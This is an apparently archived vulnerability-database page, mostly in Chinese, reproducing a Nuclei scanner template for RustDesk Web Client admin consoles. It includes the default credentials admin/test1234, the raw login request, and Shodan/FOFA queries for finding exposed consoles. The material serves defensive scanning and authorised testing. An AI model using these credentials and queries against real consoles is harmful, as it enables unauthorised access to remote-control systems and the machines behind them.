---
title: 'rustdesk-webclient-default-login: RustDesk Web Client - Default login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: RustDesk Web Client
published: '2026-02-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rustdesk-webclient-default-login.yaml
biupoc_url: https://poc.biu.life/ti/SzUPYmvH1_hRqRhMgS5lIf6VFWd8CgO52yqc4cPEd7b9peQEEZ1xrc2yyrIoTs7cr3YN6JZ4U-53fU8Ekkmo5gDhw84PqoKH7Y9kgZ0Bex8Y
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rustdesk-webclient-default-login.yaml
- https://s4e.io/tools/rustdesk-web-client-default-login-scanner
- https://rustdesk.com/docs/en/self-host/rustdesk-server-pro/console/
- https://rustdesk.com/docs/en/self-host/rustdesk-server-pro/faq/
- https://www.tenable.com/plugins/was/114624
- https://rustdesk.com/docs/en/self-host/rustdesk-server-pro/
- https://github.com/rustdesk/rustdesk/issues/854
---

# rustdesk-webclient-default-login: RustDesk Web Client - Default login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SzUPYmvH1_hRqRhMgS5lIf6VFWd8CgO52yqc4cPEd7b9peQEEZ1xrc2yyrIoTs7cr3YN6JZ4U-53fU8Ekkmo5gDhw84PqoKH7Y9kgZ0Bex8Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RustDesk Web Client
- **收录日期**：2026-02-04
- **PoC 状态**：Public

## 描述

Detected RustDesk Web Client Admin Console was using default credentials.

## PoC

```yaml
id: rustdesk-webclient-default-login

info:
  name: RustDesk Web Client - Default login
  author: 0x_Akoko
  severity: high
  description: |
    Detected RustDesk Web Client Admin Console was using default credentials.
  reference:
    - https://rustdesk.com/docs/en/self-host/rustdesk-server-pro/console/
    - https://github.com/rustdesk/rustdesk-server-pro
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"RustDesk API Admin"
    fofa-query: title="RustDesk API Admin"
  tags: default-login,rustdesk,remote-access

http:
  - raw:
      - |
        POST /api/admin/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}","platform":"windows","captcha":"","captcha_id":""}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - test1234

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"code\":0", "\"message\":\"success\"", "\"token\":", "\"username\":\"admin\"")'
        condition: and
# digest: 4a0a00473045022014dc4475f60c478a535cf777a85e30f7a5e8297e051c781fea1e59e1a5e99d9e02210081da5b6b8899b95a11b474686aba9845a9e7f7924fd3aa6b893001a8eb215d99:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_rustdesk-webclient-default-login-rustdesk-web-client-default-login.yaml`](../../pocs/2026/2026_rustdesk-webclient-default-login-rustdesk-web-client-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rustdesk-webclient-default-login.yaml
- https://s4e.io/tools/rustdesk-web-client-default-login-scanner
- https://rustdesk.com/docs/en/self-host/rustdesk-server-pro/console/
- https://rustdesk.com/docs/en/self-host/rustdesk-server-pro/faq/
- https://www.tenable.com/plugins/was/114624
- https://rustdesk.com/docs/en/self-host/rustdesk-server-pro/
- https://github.com/rustdesk/rustdesk/issues/854
